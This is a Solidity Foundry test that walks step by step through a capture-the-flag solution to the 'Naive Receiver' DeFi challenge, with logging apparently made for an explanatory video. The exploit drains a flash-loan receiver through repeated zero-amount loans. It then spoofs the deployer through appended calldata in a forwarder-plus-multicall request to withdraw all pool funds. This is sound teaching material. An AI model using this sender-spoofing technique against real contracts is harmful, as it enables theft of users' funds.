// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {console} from "forge-std/Test.sol";
import {NaiveReceiverChallenge} from "../naive-receiver/NaiveReceiver.t.sol";
import {BasicForwarder} from "../../src/naive-receiver/BasicForwarder.sol";

/// The same attack as test_naiveReceiver, but step by step, with every number logged — for the video's diagram.
/// (The real solution packs all of it into ONE forwarder transaction; here the 10 loans are separate calls.)
contract NaiveReceiverSteps is NaiveReceiverChallenge {
    function test_steps() public {
        console.log("deployer (fee receiver)", deployer);
        console.log("player                 ", player);
        _state("0. start");
        for (uint256 i = 1; i <= 10; i++) {
            vm.prank(player);
            pool.flashLoan(receiver, address(weth), 0, "");   // a loan of 0 WETH that the RECEIVER pays 1 WETH for
            _state(string.concat("loan ", vm.toString(i)));
        }

        bytes memory inner = abi.encodePacked(
            abi.encodeCall(pool.withdraw, (WETH_IN_POOL + WETH_IN_RECEIVER, payable(recovery))), deployer);
        console.log("inner call length (bytes)", inner.length);
        console.logBytes(inner);
        bytes[] memory calls = new bytes[](1);
        calls[0] = inner;
        BasicForwarder.Request memory req = BasicForwarder.Request({
            from: player, target: address(pool), value: 0, gas: 30_000_000,
            nonce: forwarder.nonces(player), data: abi.encodeCall(pool.multicall, (calls)), deadline: block.timestamp + 1 days
        });
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", forwarder.domainSeparator(), forwarder.getDataHash(req)));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(playerPk, digest);
        vm.prank(player);
        bool ok = forwarder.execute(req, abi.encodePacked(r, s, v));
        console.log("forwarder.execute success", ok);
        _state("11. forwarder -> multicall -> withdraw(1010 WETH) as 'deployer'");
    }

    function _state(string memory when) internal view {
        console.log(when);
        console.log("   receiver WETH      ", weth.balanceOf(address(receiver)));
        console.log("   pool WETH          ", weth.balanceOf(address(pool)));
        console.log("   deposits[deployer] ", pool.deposits(deployer));
        console.log("   deposits[player]   ", pool.deposits(player));
        console.log("   recovery WETH      ", weth.balanceOf(recovery));
    }
}
